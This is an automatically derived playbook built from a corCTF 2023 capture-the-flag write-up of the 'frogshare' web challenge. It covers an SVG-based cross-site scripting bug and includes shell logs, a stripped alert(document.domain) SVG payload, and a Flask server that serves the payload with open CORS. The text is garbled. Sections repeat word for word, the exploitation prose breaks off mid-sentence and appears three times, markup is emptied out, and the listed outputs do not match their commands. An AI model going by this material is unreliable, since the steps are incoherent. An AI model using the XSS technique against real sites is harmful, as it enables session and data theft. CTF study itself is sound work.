# frogshare

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B135AC8F702A0192`
> Repository: siunam321/CTF-Writeups
> Original path: corCTF-2023/web/frogshare/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/corCTF-2023/web/frogshare/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** corCTF 2023
**Difficulty:** 

## Description

Contributor: @flocto, @Elmou (abdelmoumen) Solved by: @siunam 33 solves / 193 points Author: jazzpizazz Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Contributor: @flocto, @Elmou (abdelmoumen) Solved by: @siunam 33 solves / 193 points Author: jazzpizazz Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for frogshare and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, python, file

## Phases

### enumeration: Enumeration

Home page: In the index page (/), we can register a new account or login. Let's register an account! After logged in, we can see some shared frogs by the admin, and able to share a frog in the bottom-right corner's button: Let's create a frog! After created a frog, we can update it's detail via bottom-right corner's button: Burp Suite HTTP history: When we submit the new frog's detail, it'll send a PATCH request to /api/frog?id=, with the frog's detail in JSON format. Also, we can send an URL to

```js
import { useMemo, memo } from "react";
import "external-svg-loader";
import { Tooltip } from "react-tooltip";
import useIsMounted from "@/hooks/useIsMounted";

const Frog = memo(({ frog }) => {
    const { isMounted } = useIsMounted();

    const { name, img, creator } = frog;

    const svgProps = useMemo(() => {
        try {
            return JSON.parse(frog.svgProps);
        } catch {
            return null;
        }
    }, [frog.svgProps]);

    if (!isMounted) return null;
    return (
        <>
            
                
                    
                
                {name}
            
            
        
    );
});

Frog.displayName = "Frog";

export default Frog;
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|14:41:03(HKT)]
└> file frogshare.tar.gz   
frogshare.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 419840
┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|14:41:05(HKT)]
└> tar xf frogshare.tar.gz   
┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|14:41:09(HKT)]
└> ls -lah frogshare 
total 244K
drwxr-xr-x 8 siunam nam 4.0K Jul 26 04:00 .
drwxr-xr-x 3 siunam nam 4.0K Jul 31 14:41 ..
-rw-r--r-- 1 siunam nam 1019 Jul 26 04:00 adminbot.js
drwxr-xr-x 2 siunam nam 4.0K Jul 26 04:00 components
-rw-r--r-- 1 siunam nam  36K Jul 26 04:00 db.sqlite
-rw-r--r-- 1 siunam nam 1.4K Jul 26 04:00 Dockerfile
drwxr-xr-x 2 siunam nam 4.0K Jul 26 04:00 hooks
-rw-r--r-- 1 siunam nam   93 Jul 26 04:00 jsconfig.json
-rw-r--r-- 1 siunam nam  149 Jul 26 04:00 next.config.js
-rw-r--r-- 1 siunam nam  821 Jul 26 04:00 package.json
-rw-r--r-- 1 siunam nam 143K Jul 26 04:00 package-lock.json
drwxr-xr-x

### exploitation: Exploitation

According to PayloadsAllTheThings, we can use the following payloads: Let's use the first one: To host the SVG payload, we can use Python's http.server module and ngrok to do port forwarding: Then, update our frog's "SVG url": Go back to our shared frog: Wait... Our SVG URL is blocked by CORS (Cross-Origin Resource Sharing) due to SOP (Same Origin Policy)? According to external-svg-loader documentation, it said: Ahh, external-svg-loader uses XHR (XMLHttpRequest) to fetch files. To solve this iss

Documented artifact:

  
  
    alert(document.domain);

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:23:04(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://2eb1-[...].ngrok-free.app -> http://localhost:80            
[...]

### exploitation: Exploitation (command 2)

According to PayloadsAllTheThings, we can use the following payloads: Let's use the first one: To host the SVG payload, we can use Python's http.server module and ngrok to do port forwarding: Then, update our frog's "SVG url": Go back to our shared frog: Wait... Our SVG URL is blocked by CORS (Cross-Origin Resource Sharing) due to SOP (Same Origin Policy)? According to external-svg-loader documentation, it said: Ahh, external-svg-loader uses XHR (XMLHttpRequest) to fetch files. To solve this iss

```bash
┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:22:41(HKT)]
└> cat payload.svg

  
  
    alert(document.domain);
  

┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:22:44(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:23:04(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://2eb1-[...].ngrok-free.app -> http://localhost:80            
[...]

### exploitation: Exploitation (command 3)

According to PayloadsAllTheThings, we can use the following payloads: Let's use the first one: To host the SVG payload, we can use Python's http.server module and ngrok to do port forwarding: Then, update our frog's "SVG url": Go back to our shared frog: Wait... Our SVG URL is blocked by CORS (Cross-Origin Resource Sharing) due to SOP (Same Origin Policy)? According to external-svg-loader documentation, it said: Ahh, external-svg-loader uses XHR (XMLHttpRequest) to fetch files. To solve this iss

```python
#!/usr/bin/env python3
from flask import Flask, send_file
from flask_cors import CORS

app = Flask(__name__)

# Access-Control-Allow-Origin: *
CORS(app)

@app.route('/payload')
def serveSvgPayload():
    svgPayloadFile = 'payload.svg'
    return send_file(svgPayloadFile)

if __name__ == '__main__':
    app.run(port=80, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:23:04(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://2eb1-[...].ngrok-free.app -> http://localhost:80            
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `corCTF-2023/web/frogshare/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/corCTF-2023/web/frogshare/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
